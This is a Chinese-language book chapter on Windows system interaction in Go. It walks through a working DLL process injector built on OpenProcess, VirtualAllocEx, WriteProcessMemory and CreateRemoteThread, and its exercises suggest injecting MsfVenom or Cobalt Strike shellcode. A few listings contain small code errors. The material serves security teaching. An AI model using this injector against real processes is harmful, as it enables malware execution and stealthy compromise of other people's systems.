# 第12章：Windows 系统交互与分析

## 摘要

开发针对 Microsoft Windows 的攻击，方法数不胜数，一章远远讲不完。因此我们不打算逐一讨论，而是介绍并研究几项技术，无论是在最初的突破阶段，还是在后渗透阶段，它们都有助于你攻击 Windows。

在讨论 Microsoft API 文档和一些安全问题之后，我们会介绍三个主题。第一，使用 Go 的核心 `syscall` 包，通过执行进程注入与各种系统级 Windows API 交互。第二，探索 Go 中处理 Windows 可移植可执行文件（Portable Executable，PE）格式的核心包，并编写一个 PE 文件格式解析器。第三，讨论如何在原生 Go 代码中使用 C 代码。要构造新颖的 Windows 攻击，你需要掌握这些实用技术。

## Windows API 中的 `OpenProcess()` 函数

要攻击 Windows，就要了解 Windows API。我们通过研究 `OpenProcess()` 函数来熟悉 Windows API 文档，该函数用于获取远程进程的句柄。`OpenProcess()` 的文档位于 `https://docs.microsoft.com/en-us/windows/desktop/api/processthreadsapi/nf-processthreadsapi-openprocess/`。图 12-1 展示了该函数对象的属性详情。

![图 12-1](images/12-1.png)

*图 12-1：Windows API 中 `OpenProcess()` 的对象结构*

在这个例子里，可以看到该对象与 Go 中的结构体类型非常相似。然而，C++ 结构体的字段类型不一定与 Go 的类型一一对应，Microsoft 数据类型也并不总是与 Go 数据类型匹配。

Windows 数据类型的定义参考位于 `https://docs.microsoft.com/en-us/windows/desktop/WinProg/windows-data-types/`，在把 Windows 数据类型对应到 Go 的相应数据类型时很有帮助。表 12-1 列出了本章后面的进程注入示例中会用到的类型转换。

表 12-1：Windows 数据类型到 Go 数据类型的映射

| Windows 数据类型 | Go 数据类型 |
| :--- | :--- |
| BOOLEAN | byte |
| BOOL | int32 |
| BYTE | byte |
| DWORD | uint32 |
| DWORD32 | uint32 |
| DWORD64 | uint64 |
| WORD | uint16 |
| HANDLE | uintptr（无符号整数指针） |
| LPVOID | uintptr |
| SIZE_T | uintptr |
| LPCVOID | uintptr |
| HMODULE | uintptr |
| LPCSTR | uintptr |
| LPDWORD | uintptr |

Go 文档把 `uintptr` 数据类型定义为“一种大到足以容纳任何指针的位模式的整数类型”。这是一种特殊的数据类型，稍后在第 266 页的“`unsafe.Pointer` 和 `uintptr` 类型”一节讨论 Go 的 `unsafe` 包和类型转换时，你会看到这一点。现在，先把 Windows API 文档看完。

接下来应该查看对象的参数，文档的 Parameters 部分有详细介绍。例如，第一个参数 `dwDesiredAccess` 说明进程句柄应具备的访问级别。然后，Return Value 部分定义了系统调用成功和失败时各自的预期返回值（图 12-2）。

![图 12-2](images/12-2.png)

*图 12-2：预期返回值的定义*

在接下来的示例代码中使用 `syscall` 包时，我们会利用 `GetLastError` 返回的错误信息，这会略微偏离标准的错误处理方式（例如 `if err != nil` 语法）。

Windows API 文档的最后一部分是 Requirements，其中有一些重要细节，如图 12-3 所示。最后一行定义了动态链接库（dynamic link library，DLL），其中包含可导出的函数（如 `OpenProcess()`），在构建 Windows DLL 模块的变量声明时必须用到。换句话说，如果不知道对应的 Windows DLL 模块，我们就无法从 Go 调用相关的 Windows API 函数。随着后面进程注入示例的展开，这一点会更清楚。

![图 12-3](images/12-3.png)

*图 12-3：Requirements 部分定义了调用该 API 所需的库*

## `unsafe.Pointer` 和 `uintptr` 类型

在使用 Go 的 `syscall` 包时，我们几乎一定要绕开 Go 的类型安全保护。原因在于，例如我们需要建立共享内存结构，并在 Go 与 C 之间执行类型转换。本节介绍操作内存所需的基础知识，但你也应该进一步阅读 Go 的官方文档。

我们将使用 Go 的 `unsafe` 包（第 9 章提到过）来绕过 Go 的安全防护，该包包含可以绕开 Go 程序类型安全的操作。Go 给出了四条基本准则：

- 任何类型的指针值都可以转换成 `unsafe.Pointer`。
- `unsafe.Pointer` 可以转换成任何类型的指针值。
- `uintptr` 可以转换成 `unsafe.Pointer`。
- `unsafe.Pointer` 可以转换成 `uintptr`。

> **警告**：请记住，导入了 `unsafe` 包的包可能无法移植，而且尽管 Go 通常保证 Go 1 版本的兼容性，使用 `unsafe` 包会让这一保证完全失效。

`uintptr` 类型允许你在原生安全类型之间执行类型转换或运算，等等。尽管 `uintptr` 是整数类型，但它被广泛用来表示内存地址。与类型安全的指针一起使用时，Go 原生的垃圾回收器（GC）会在运行时维护相关的引用。

然而，一旦引入 `unsafe.Pointer`，情况就变了。回想一下，`uintptr` 本质上只是一个无符号整数。如果用 `unsafe.Pointer` 创建了一个指针值，再把它赋值给 `uintptr`，就无法保证 Go 的 GC 会维护所引用内存地址上的值的完整性。图 12-4 进一步说明了这个问题。

![图 12-4](images/12-4.png)

*图 12-4：使用 `uintptr` 和 `unsafe.Pointer` 时的潜在危险指针*

图的上半部分描述的是 `uintptr` 引用 Go 类型安全指针的情况，因此它在运行时会保持该引用，并受到严格的垃圾回收管理。图的下半部分表明，`uintptr` 虽然引用的是 `unsafe.Pointer` 类型，却可能被垃圾回收，因为 Go 既不保留也不管理指向任意数据类型的指针。清单 12-1 展示了这个问题。

```go
func state() {
	var onload = createEvents("onload") ❶
	var receive = createEvents("receive") ❷
	var success = createEvents("success") ❸
	mapEvents := make(map[string]interface{})
	mapEvents["messageOnload"] = unsafe.Pointer(onload)
	mapEvents["messageReceive"] = unsafe.Pointer(receive) ❹
	mapEvents["messageSuccess"] = uintptr(unsafe.Pointer(success)) ❺
	//This line is safe – retains orginal value
	fmt.Println(*(*string)(mapEvents["messageReceive"].(unsafe.Pointer))) ❻
	//This line is unsafe – original value could be garbage collected
	fmt.Println(*(*string)(unsafe.Pointer(mapEvents["messageSuccess"].(uintptr)))) ❼
}

func createEvents(s string) *string {
	return &s
}
```

*清单 12-1：将 `uintptr` 与 `unsafe.Pointer` 一起使用，既有安全的写法，也有不安全的写法*

例如，这段代码可能出自某人创建状态机的尝试。代码中有三个变量，通过调用 `createEvents()` 函数，分别被赋予 `onload` ❶、`receive` ❷ 和 `success` ❸ 的指针值。然后我们创建一个 map，键的类型为 `string`，值的类型为 `interface{}`。使用 `interface{}` 类型是因为它可以接收不同类型的数据。这里用它来同时接收 `unsafe.Pointer` ❹ 和 `uintptr` ❺ 的值。

此时，你很可能已经发现了危险的代码。虽然 `mapEvents["messageReceive"]` 这个 map 条目 ❹ 的类型是 `unsafe.Pointer`，但它仍然保持着对 `receive` 变量 ❷ 的原始引用，并且会像最初一样提供一致的输出 ❻。相反，`mapEvents["messageSuccess"]` 这个 map 条目 ❺ 的类型是 `uintptr`。这意味着，一旦引用 `success` 变量的 `unsafe.Pointer` 值被赋给 `uintptr` 类型，`success` 变量 ❸ 就可以被垃圾回收。再强调一次，`uintptr` 只是一个保存内存地址字面整数值的类型，并不是对指针的引用。因此，无法保证会产生预期的输出 ❼，因为该值可能已经不存在了。

有没有办法安全地同时使用 `uintptr` 和 `unsafe.Pointer`？可以利用 `runtime.KeepAlive` 做到，它能够阻止变量被垃圾回收。修改前面的代码块来看看（清单 12-2）。

```go
func state() {
	var onload = createEvents("onload")
	var receive = createEvents("receive")
	var success = createEvents("success") ❶
	mapEvents := make(map[string]interface{})
	mapEvents["messageOnload"] = unsafe.Pointer(onload)
	mapEvents["messageReceive"] = unsafe.Pointer(receive)
	mapEvents["messageSuccess"] = uintptr(unsafe.Pointer(success)) ❷
	//This line is safe – retains orginal value
	fmt.Println(*(*string)(mapEvents["messageReceive"].(unsafe.Pointer)))
	//This line is unsafe – original value could be garbage collected
	fmt.Println(*(*string)(unsafe.Pointer(mapEvents["messageSuccess"].(uintptr))))
	runtime.KeepAlive(success) ❸
}

func createEvents(s string) *string {
	return &s
}
```

*清单 12-2：使用 `runtime.KeepAlive()` 函数阻止变量被垃圾回收*

说真的，我们只添加了一小行代码 ❸！`runtime.KeepAlive(success)` 这行代码告诉 Go 运行时，要保证 `success` 变量一直可访问，直到被显式释放或运行状态结束。这意味着，尽管 `success` 变量 ❶ 以 `uintptr` 的形式保存 ❷，但由于显式调用了 `runtime.KeepAlive()`，它不会被垃圾回收。

请注意，Go 的 `syscall` 包到处都在使用 `uintptr(unsafe.Pointer())`，虽然某些函数（如 `syscall9()`）通过例外处理具备类型安全，但并非所有函数都是如此。此外，在你自己的项目代码里折腾时，几乎一定会遇到需要以不安全的方式操作堆或栈内存的情况。

## 使用 `syscall` 包执行进程注入

我们经常需要把自己的代码注入到进程中。可能是想获得对系统的远程命令行访问（shell），也可能是想在没有源代码时调试一个正在运行的应用。理解进程注入的机制，还能帮你完成更有意思的任务，例如加载驻留内存的恶意软件或挂钩函数。无论是哪种目的，本节都会演示如何使用 Go 与 Microsoft Windows API 交互来执行进程注入。我们将把存放在磁盘上的载荷注入到已有进程的内存中。图 12-5 描述了整个事件链。

![图 12-5](images/12-5.png)

*图 12-5：基本的进程注入*

第 1 步，使用 `OpenProcess()` Windows 函数建立进程句柄，并指定所需的进程访问权限。无论处理的是本地进程还是远程进程，这都是进程级交互的前提。

获得所需的进程句柄后，在第 2 步中，把它与 `VirtualAllocEx()` Windows 函数一起使用，在远程进程内分配虚拟内存。要把字节级的代码（如 shellcode 或 DLL）加载到远程进程的内存中，这一步必不可少。

第 3 步，使用 `WriteProcessMemory()` Windows 函数把字节级的代码加载到内存中。注入进行到这一步时，作为攻击者的我们可以自行决定如何发挥创意来处理 shellcode 或 DLL。在尝试弄懂一个正在运行的程序时，这里也是你可能需要注入调试代码的地方。

最后，第 4 步，使用 `CreateRemoteThread()` Windows 函数调用 Windows 原生导出的 DLL 函数，例如位于 `Kernel32.dll` 中的 `LoadLibraryA()`，这样就能执行之前通过 `WriteProcessMemory()` 放入进程的代码。

上述四个步骤是一个基本的进程注入示例。在整个进程注入示例中，我们还会定义一些额外的文件和函数，这里不一定会介绍到，但遇到它们时我们会详细说明。

### 定义 Windows DLL 并为变量赋值

第一步是创建清单 12-3 中的 `winmods` 文件。（所有位于 / 根路径下的代码清单，都在所提供的 GitHub 仓库 `https://github.com/blackhat-go/bhg/` 中。）该文件定义了 Windows 原生的 DLL，它们维护着导出的系统级 API，我们会通过 Go 的 `syscall` 包调用这些 API。`winmods` 文件中声明并赋值的 Windows DLL 模块引用比我们的示例项目所需的要多，但我们仍把它们记录下来，以便你在更高级的注入代码中使用。

```go
import "syscall"

var (
	❶ ModKernel32 = syscall.NewLazyDLL("kernel32.dll")
	modUser32   = syscall.NewLazyDLL("user32.dll")
	modAdvapi32 = syscall.NewLazyDLL("Advapi32.dll")

	ProcOpenProcessToken      = modAdvapi32.NewProc("GetProcessToken")
	ProcLookupPrivilegeValueW = modAdvapi32.NewProc("LookupPrivilegeValueW")
	ProcLookupPrivilegeNameW  = modAdvapi32.NewProc("LookupPrivilegeNameW")
	ProcAdjustTokenPrivileges = modAdvapi32.NewProc("AdjustTokenPrivileges")
	ProcGetAsyncKeyState      = modUser32.NewProc("GetAsyncKeyState")
	ProcVirtualAlloc          = ModKernel32.NewProc("VirtualAlloc")
	ProcCreateThread          = ModKernel32.NewProc("CreateThread")
	ProcWaitForSingleObject   = ModKernel32.NewProc("WaitForSingleObject")
	ProcVirtualAllocEx        = ModKernel32.NewProc("VirtualAllocEx")
	ProcVirtualFreeEx         = ModKernel32.NewProc("VirtualFreeEx")
	ProcCreateRemoteThread    = ModKernel32.NewProc("CreateRemoteThread")
	ProcGetLastError          = ModKernel32.NewProc("GetLastError")
	ProcWriteProcessMemory    = ModKernel32.NewProc("WriteProcessMemory")
	❷ ProcOpenProcess         = ModKernel32.NewProc("OpenProcess")
	ProcGetCurrentProcess     = ModKernel32.NewProc("GetCurrentProcess")
	ProcIsDebuggerPresent     = ModKernel32.NewProc("IsDebuggerPresent")
	ProcGetProcAddress        = ModKernel32.NewProc("GetProcAddress")
	ProcCloseHandle           = ModKernel32.NewProc("CloseHandle")
	ProcGetExitCodeThread     = ModKernel32.NewProc("GetExitCodeThread")
)
```

*清单 12-3：`winmods` 文件（[/ch-12/procInjector/winsys/winmods.go](https://github.com/blackhat-go/bhg/blob/master/ch-12/procInjector/winsys/winmods.go)）*

我们使用 `NewLazyDLL()` 方法加载 `Kernel32` DLL ❶。`Kernel32` 管理着 Windows 内部的许多进程功能，例如寻址、句柄处理、内存分配等等。（值得一提的是，从 Go 1.12.2 版本起，你可以使用新增的几个函数 `LoadLibraryEx()` 和 `NewLazySystemDLL()` 来更好地加载 DLL，并防止系统 DLL 劫持攻击。）

在与 DLL 交互之前，必须先建立可以在代码中使用的变量。为此，我们对每个要用到的 API 调用 `module.NewProc`。在 ❷ 处，我们针对 `OpenProcess()` 调用它，并把结果赋给名为 `ProcOpenProcess` 的导出变量。选用 `OpenProcess()` 是任意的，只是为了演示如何把任何导出的 Windows DLL 函数赋给一个有描述性的变量名。

### 使用 Windows API `OpenProcess` 获取进程 token

接下来，我们构建 `OpenProcessHandle()` 函数，用它来获取进程句柄 token。在代码中我们很可能会交替使用 token 和句柄这两个术语，但请明白，Windows 系统中的每个进程都有唯一的进程 token。它提供了一种强制执行相关安全模型的手段，例如强制完整性控制（Mandatory Integrity Control），这是一个复杂的安全模型（也值得研究，以便更熟悉进程级的机制）。例如，安全模型包括进程级的权限和特权等内容，并规定了非特权进程和提升权限的进程如何相互交互。

首先来看看 Windows API 文档中是如何定义 C++ 的 `OpenProcess()` 数据结构的（清单 12-4）。我们将把这个对象定义成要从原生 Windows C++ 代码中调用的样子。不过，我们并不打算这样做，因为我们定义这个对象是为了配合 Go 的 `syscall` 包使用。因此，需要把这个对象转换成标准的 Go 数据类型。

```c
HANDLE OpenProcess(
	DWORD ❶ dwDesiredAccess,
	BOOL bInheritHandle,
	DWORD dwProcessId
);
```

*清单 12-4：任意的 Windows C++ 对象和数据类型*

第一个必须完成的任务，是把 `DWORD` ❶ 转换成 Go 中可用的类型。Microsoft 把 `DWORD` 定义为 32 位无符号整数，对应 Go 的 `uint32` 类型。`DWORD` 值声明它必须包含 `dwDesiredAccess`，或者如文档所述，“一个或多个进程访问权限”。进程访问权限规定了在给定有效进程 token 的情况下，我们希望对进程采取的操作。

我们想声明各种进程访问权限。由于这些值不会改变，因此把相关的值放到 Go 的常量文件中，如清单 12-5 所示。清单中的每一行定义一种进程访问权限。该清单几乎包含了所有可用的进程访问权限，但我们只会用到获取进程句柄所需的那些。

```go
const (
	// docs.microsoft.com/en-us/windows/desktop/ProcThread/process-security-and-access-rights
	PROCESS_CREATE_PROCESS            = 0x0080
	PROCESS_CREATE_THREAD             = 0x0002
	PROCESS_DUP_HANDLE                = 0x0040
	PROCESS_QUERY_INFORMATION         = 0x0400
	PROCESS_QUERY_LIMITED_INFORMATION = 0x1000
	PROCESS_SET_INFORMATION           = 0x0200
	PROCESS_SET_QUOTA                 = 0x0100
	PROCESS_SUSPEND_RESUME            = 0x0800
	PROCESS_TERMINATE                 = 0x0001
	PROCESS_VM_OPERATION              = 0x0008
	PROCESS_VM_READ                   = 0x0010
	PROCESS_VM_WRITE                  = 0x0020
	PROCESS_ALL_ACCESS                = 0x001F0FFF
)
```

*清单 12-5：声明进程访问权限的常量部分（[/ch-12/procInjector/winsys/constants.go](https://github.com/blackhat-go/bhg/blob/master/ch-12/procInjector/winsys/constants.go)）*

清单 12-5 中定义的所有进程访问权限，都与各自的十六进制常量值相对应，这是把它们赋给 Go 变量所需的格式。

在查看清单 12-6 之前，我们想先说明一点：接下来大多数进程注入函数（不只是 `OpenProcessHandle()`）都会接收一个 `Inject` 类型的自定义对象，并返回 `error` 类型的值。`Inject` 结构体对象（清单 12-6）包含若干值，这些值会通过 `syscall` 提供给相关的 Windows 函数。

```go
type Inject struct {
	Pid              uint32
	DllPath          string
	DLLSize          uint32
	Privilege        string
	RemoteProcHandle uintptr
	Lpaddr           uintptr
	LoadLibAddr      uintptr
	RThread          uintptr
	Token            TOKEN
}

type TOKEN struct {
	tokenHandle syscall.Token
}
```

*清单 12-6：用于保存若干进程注入数据类型的 `Inject` 结构体（[/ch-12/procInjector/winsys/models.go](https://github.com/blackhat-go/bhg/blob/master/ch-12/procInjector/winsys/models.go)）*

清单 12-7 展示了我们的第一个实际函数 `OpenProcessHandle()`。来看看下面的代码块，并讨论其中的细节。

```go
func OpenProcessHandle(i *Inject) error {
	❶ var rights uint32 = PROCESS_CREATE_THREAD |
		PROCESS_QUERY_INFORMATION |
		PROCESS_VM_OPERATION |
		PROCESS_VM_WRITE |
		PROCESS_VM_READ
	❷ var inheritHandle uint32 = 0
	❸ var processID uint32 = i.Pid
	❹ remoteProcHandle, _, ❺ lastErr := ProcOpenProcess.Call❻(
		uintptr(rights), // DWORD dwDesiredAccess
		uintptr(inheritHandle), // BOOL bInheritHandle
		uintptr(processID)) // DWORD dwProcessId
	if remoteProcHandle == 0 {
		return errors.Wrap(lastErr, `[!] ERROR : Can't Open Remote Process. Maybe running w elevated integrity?`)
	}
	i.RemoteProcHandle = remoteProcHandle
	fmt.Printf("[-] Input PID: %v\n", i.Pid)
	fmt.Printf("[-] Input DLL: %v\n", i.DllPath)
	fmt.Printf("[+] Process handle: %v\n", unsafe.Pointer(i.RemoteProcHandle))
	return nil
}
```

*清单 12-7：用于获取进程句柄的 `OpenProcessHandle()` 函数（[/ch-12/procInjector/winsys/inject.go](https://github.com/blackhat-go/bhg/blob/master/ch-12/procInjector/winsys/inject.go)）*

代码首先把进程访问权限赋给名为 `rights` 的 `uint32` 变量 ❶。实际赋的值包括 `PROCESS_CREATE_THREAD`，它允许我们在远程进程上创建线程；其后是 `PROCESS_QUERY_INFORMATION`，让我们能够通用地查询远程进程的详情；最后三个进程访问权限 `PROCESS_VM_OPERATION`、`PROCESS_VM_WRITE` 和 `PROCESS_VM_READ`，都是用于管理远程进程虚拟内存的访问权限。

接下来声明的变量 `inheritHandle` ❷ 决定新的进程句柄是否继承现有句柄。我们传入 0 表示布尔值 false，因为我们想要一个新的进程句柄。紧随其后的是 `processID` ❸ 变量，其中包含受害进程的 PID。这期间，我们让变量类型与 Windows API 文档保持一致，因此所声明的两个变量的类型都是 `uint32`。这种模式一直持续到我们使用 `ProcOpenProcess.Call()` ❻ 进行系统调用。

`.Call()` 方法接收数量不定的 `uintptr` 值，如果查看 `Call()` 函数的签名，它的参数会被字面地声明为 `...uintptr`。此外，返回值类型被指定为 `uintptr` ❹ 和 `error` ❺。而且，错误值被命名为 `lastErr` ❺，你可以在 Windows API 文档中找到对它的引用，它包含由实际被调用函数定义的返回错误值。

### 使用 Windows API `VirtualAllocEx` 操作内存

既然已经有了远程进程句柄，我们就需要一种方法在远程进程中分配虚拟内存。这样做是为了在写入之前先留出一块内存区域并初始化它。现在就来实现。把清单 12-8 中定义的函数紧接着放在清单 12-7 中定义的函数之后。（在浏览进程注入代码的过程中，我们会一个接一个地追加函数。）

```go
func VirtualAllocEx(i *Inject) error {
	var flAllocationType uint32 = MEM_COMMIT | MEM_RESERVE
	var flProtect uint32 = PAGE_EXECUTE_READWRITE
	lpBaseAddress, _, lastErr := ProcVirtualAllocEx.Call(
		i.RemoteProcHandle, // HANDLE hProcess
		uintptr(nullRef), // LPVOID lpAddress ❶
		uintptr(i.DLLSize), // SIZE_T dwSize
		uintptr(flAllocationType), // DWORD flAllocationType
		// https://docs.microsoft.com/en-us/windows/desktop/Memory/memory-protection-constants
		uintptr(flProtect)) // DWORD flProtect
	if lpBaseAddress == 0 {
		return errors.Wrap(lastErr, "[!] ERROR : Can't Allocate Memory On Remote Process.")
	}
	i.Lpaddr = lpBaseAddress
	fmt.Printf("[+] Base memory address: %v\n", unsafe.Pointer(i.Lpaddr))
	return nil
}
```

*清单 12-8：通过 `VirtualAllocEx` 在远程进程中分配一块内存区域（[/ch-12/procInjector/winsys/inject.go](https://github.com/blackhat-go/bhg/blob/master/ch-12/procInjector/winsys/inject.go)）*

与前面的 `OpenProcess()` 系统调用不同，这里通过 `nullRef` 变量 ❶ 引入了一个新的细节。Go 把 `nil` 关键字保留用于所有表示空值的场合。然而，它是一个有类型的值，这意味着不带类型地通过系统调用直接传递它，会导致运行时错误或类型转换错误，无论哪种都是糟糕的局面。本例中的解决办法很简单：声明一个值为 0 的变量，例如整数。这样，接收方 Windows 函数就可以可靠地把这个 0 值当作空值来传递和解释。

### 使用 Windows API `WriteProcessMemory` 写入内存

接下来，我们使用 `WriteProcessMemory()` 函数，向之前用 `VirtualAllocEx()` 函数初始化的远程进程内存区域写入数据。在清单 12-9 中，我们让事情保持简单：按文件路径调用 DLL，而不是把整个 DLL 的代码写入内存。

```go
func WriteProcessMemory(i *Inject) error {
	var nBytesWritten *byte
	dllPathBytes, err := syscall.BytePtrFromString(i.DllPath) ❶
	if err != nil {
		return err
	}
	writeMem, _, lastErr := ProcWriteProcessMemory.Call(
		i.RemoteProcHandle, // HANDLE hProcess
		i.Lpaddr, // LPVOID lpBaseAddress
		uintptr(unsafe.Pointer(dllPathBytes)), // LPCVOID lpBuffer ❷
		uintptr(i.DLLSize), // SIZE_T nSize
		uintptr(unsafe.Pointer(nBytesWritten))) // SIZE_T *lpNumberOfBytesWritten
	if writeMem == 0 {
		return errors.Wrap(lastErr, "[!] ERROR : Can't write to process memory.")
	}
	return nil
}
```

*清单 12-9：把 DLL 文件路径写入远程进程内存（[/ch-12/procInjector/winsys/inject.go](https://github.com/blackhat-go/bhg/blob/master/ch-12/procInjector/winsys/inject.go)）*

第一个值得注意的 `syscall` 函数是 `BytePtrFromString()` ❶，这是一个便利函数，它接收一个字符串，返回字节切片中以 0 为索引的基地址指针，我们把它赋给 `dllPathBytes`。

最后，我们终于看到了 `unsafe.Pointer` 的实际作用。`ProcWriteProcessMemory.Call` 的第三个参数，在 Windows API 规范中被定义为“lpBuffer——指向缓冲区的指针，该缓冲区包含要写入指定进程地址空间的数据”。为了把 `dllPathBytes` 中定义的 Go 指针值传递给接收方 Windows 函数，我们使用 `unsafe.Pointer` 来绕开类型转换。这里最后要说明的一点是，`uintptr` 和 `unsafe.Pointer` ❷ 的用法是可以接受的安全用法，因为两者都是内联使用的，而且并不打算把返回值赋给变量留作以后复用。

### 使用 Windows API `GetProcessAddress` 查找 `LoadLibraryA`

`Kernel32.dll` 导出了一个名为 `LoadLibraryA()` 的函数，所有 Windows 版本上都有它。Microsoft 文档指出，`LoadLibraryA()`“将指定的模块加载到调用进程的地址空间中。指定的模块可能会导致其他模块被加载”。在创建执行实际进程注入所需的远程线程之前，我们需要先获取 `LoadLibraryA()` 的内存地址。可以用 `GetLoadLibAddress()` 函数来做到这一点，它是前面提到的那些辅助函数之一（清单 12-10）。

```go
func GetLoadLibAddress(i *Inject) error {
	var llibBytePtr *byte
	llibBytePtr, err := syscall.BytePtrFromString("LoadLibraryA") ❶
	if err != nil {
		return err
	}
	lladdr, _, lastErr := ProcGetProcAddress.Call❷(
		ModKernel32.Handle(), // HMODULE hModule ❸
		uintptr(unsafe.Pointer(llibBytePtr))) // LPCSTR lpProcName ❹
	if &lladdr == nil {
		return errors.Wrap(lastErr, "[!] ERROR : Can't get process address.")
	}
	i.LoadLibAddr = lladdr
	fmt.Printf("[+] Kernel32.Dll memory address: %v\n", unsafe.Pointer(ModKernel32.Handle()))
	fmt.Printf("[+] Loader memory address: %v\n", unsafe.Pointer(i.LoadLibAddr))
	return nil
}
```

*清单 12-10：使用 `GetProcessAddress()` Windows 函数获取 `LoadLibraryA()` 的内存地址（[/ch-12/procInjector/winsys/inject.go](https://github.com/blackhat-go/bhg/blob/master/ch-12/procInjector/winsys/inject.go)）*

我们使用 `GetProcessAddress()` Windows 函数来确定 `LoadLibraryA()` 的基内存地址，调用 `CreateRemoteThread()` 函数时需要用到它。`ProcGetProcAddress.Call()` ❷ 函数接收两个参数：第一个是 `Kernel32.dll` 的句柄 ❸，其中包含我们感兴趣的导出函数（`LoadLibraryA()`）；第二个是由字面字符串 `"LoadLibraryA"` ❶ 转换得到的字节切片的以 0 为索引的基指针 ❹。

### 使用 Windows API `CreateRemoteThread` 执行恶意 DLL

我们使用 `CreateRemoteThread()` Windows 函数，针对远程进程的虚拟内存区域创建一个线程。如果该区域恰好是 `LoadLibraryA()`，我们现在就有办法加载并执行包含恶意 DLL 文件路径的那块内存区域。来看看清单 12-11 中的代码。

```go
func CreateRemoteThread(i *Inject) error {
	var threadId uint32 = 0
	var dwCreationFlags uint32 = 0
	remoteThread, _, lastErr := ProcCreateRemoteThread.Call❶(
		i.RemoteProcHandle, // HANDLE hProcess ❷
		uintptr(nullRef), // LPSECURITY_ATTRIBUTES lpThreadAttributes
		uintptr(nullRef), // SIZE_T dwStackSize
		i.LoadLibAddr, // LPTHREAD_START_ROUTINE lpStartAddress ❸
		i.Lpaddr, // LPVOID lpParameter ❹
		uintptr(dwCreationFlags), // DWORD dwCreationFlags
		uintptr(unsafe.Pointer(&threadId)), // LPDWORD lpThreadId
	)
	if remoteThread == 0 {
		return errors.Wrap(lastErr, "[!] ERROR : Can't Create Remote Thread.")
	}
	i.RThread = remoteThread
	fmt.Printf("[+] Thread identifier created: %v\n", unsafe.Pointer(&threadId))
	fmt.Printf("[+] Thread handle created: %v\n", unsafe.Pointer(i.RThread))
	return nil
}
```

*清单 12-11：使用 `CreateRemoteThread()` Windows 函数执行进程注入（[/ch-12/procInjector/winsys/inject.go](https://github.com/blackhat-go/bhg/blob/master/ch-12/procInjector/winsys/inject.go)）*

`ProcCreateRemoteThread.Call()` ❶ 函数总共接收七个参数，但本例只会用到其中三个。相关的参数是：包含受害进程句柄的 `RemoteProcHandle` ❷，包含线程要调用的起始例程（本例中为 `LoadLibraryA()`）的 `LoadLibAddr` ❸，以及最后那个指向虚拟分配内存的指针 ❹，该内存保存着载荷的位置。

### 使用 Windows API `WaitforSingleObject` 验证注入

我们使用 `WaitforSingleObject()` Windows 函数来识别某个特定对象何时处于信号状态。这与进程注入相关，因为我们想等待线程执行完毕，避免过早退出。我们来简要讨论清单 12-12 中的函数定义。

```go
func WaitForSingleObject(i *Inject) error {
	var dwMilliseconds uint32 = INFINITE
	var dwExitCode uint32
	rWaitValue, _, lastErr := ProcWaitForSingleObject.Call( ❶
		i.RThread, // HANDLE hHandle
		uintptr(dwMilliseconds)) // DWORD dwMilliseconds
	if rWaitValue != 0 {
		return errors.Wrap(lastErr, "[!] ERROR : Error returning thread wait state.")
	}
	success, _, lastErr := ProcGetExitCodeThread.Call( ❷
		i.RThread, // HANDLE hThread
		uintptr(unsafe.Pointer(&dwExitCode))) // LPDWORD lpExitCode
	if success == 0 {
		return errors.Wrap(lastErr, "[!] ERROR : Error returning thread exit code.")
	}
	closed, _, lastErr := ProcCloseHandle.Call(i.RThread) // HANDLE hObject ❸
	if closed == 0 {
		return errors.Wrap(lastErr, "[!] ERROR : Error closing thread handle.")
	}
	return nil
}
```

*清单 12-12：使用 `WaitforSingleObject()` Windows 函数确保线程成功执行（[/ch-12/procInjector/winsys/inject.go](https://github.com/blackhat-go/bhg/blob/master/ch-12/procInjector/winsys/inject.go)）*

这段代码中有三件值得注意的事。第一，`ProcWaitForSingleObject.Call()` 系统调用 ❶ 传入的是清单 12-11 返回的线程句柄，第二个参数传入的等待值是 `INFINITE`，表示与该事件关联的过期时间为无限。

接下来，`ProcGetExitCodeThread.Call()` ❷ 用于确定线程是否成功终止。如果成功，`LoadLibraryA` 应该已被调用，我们的 DLL 也已被执行。最后，就像对几乎所有句柄都要负责任地清理一样，我们传入 `ProcCloseHandle.Call()` 系统调用 ❸，以便干净地关闭该线程对象的句柄。

### 使用 Windows API `VirtualFreeEx` 清理

我们使用 `VirtualFreeEx()` Windows 函数来释放（或者说取消提交）在清单 12-8 中通过 `VirtualAllocEx()` 分配的虚拟内存。这是负责任地清理内存所必需的，因为考虑到注入远程进程的代码的整体大小（例如整个 DLL），初始化的内存区域可能相当大。来看看这段代码（清单 12-13）。

```go
func VirtualFreeEx(i *Inject) error {
	var dwFreeType uint32 = MEM_RELEASE
	var size uint32 = 0 //Size must be 0 to MEM_RELEASE all of the region
	rFreeValue, _, lastErr := ProcVirtualFreeEx.Call❶(
		i.RemoteProcHandle, // HANDLE hProcess ❷
		i.Lpaddr, // LPVOID lpAddress ❸
		uintptr(size), // SIZE_T dwSize ❹
		uintptr(dwFreeType)) // DWORD dwFreeType ❺
	if rFreeValue == 0 {
		return errors.Wrap(lastErr, "[!] ERROR : Error freeing process memory.")
	}
	fmt.Println("[+] Success: Freed memory region")
	return nil
}
```

*清单 12-13：使用 `VirtualFreeEx()` Windows 函数释放虚拟内存（[/ch-12/procInjector/winsys/inject.go](https://github.com/blackhat-go/bhg/blob/master/ch-12/procInjector/winsys/inject.go)）*

`ProcVirtualFreeEx.Call()` 函数 ❶ 接收四个参数。第一个是远程进程句柄 ❷，对应要释放其内存的进程。下一个参数是指向待释放内存位置的指针 ❸。

注意，名为 `size` ❹ 的变量被赋值为 0。按照 Windows API 规范的规定，这是把整个内存区域释放回可回收状态所必需的。最后，我们传入 `MEM_RELEASE` 操作 ❺ 来彻底释放进程内存（我们对进程注入的讨论也到此结束）。

### 附加练习

与本书其他章节一样，如果你边读边写代码、做实验，这一章会给你最大的收获。因此，我们用一些挑战或可能性来结束本节，以扩展已经涵盖的想法：

- 创建代码注入时，最重要的方面之一是维护一套足以检查和调试进程执行的可用工具链。下载并安装 Process Hacker 和 Process Monitor 这两个工具。然后使用 Process Hacker，定位 `Kernel32` 和 `LoadLibrary` 的内存地址。顺便找到进程句柄，看看完整性级别以及固有特权。现在把你的代码注入同一个受害进程，并找到那个线程。
- 可以把进程注入示例扩展得不那么简单。例如，不从磁盘文件路径加载载荷，而是使用 MsfVenom 或 Cobalt Strike 生成 shellcode，并直接把它加载到进程内存中。这需要你修改 `VirtualAllocEx` 和 `LoadLibrary`。
- 创建一个 DLL，并把它的全部内容加载到内存中。这与上一个练习类似，区别在于你要加载的是整个 DLL，而不是 shellcode。使用 Process Monitor 设置路径过滤器、进程过滤器或两者，观察系统 DLL 的加载顺序。是什么在防止 DLL 加载顺序劫持？
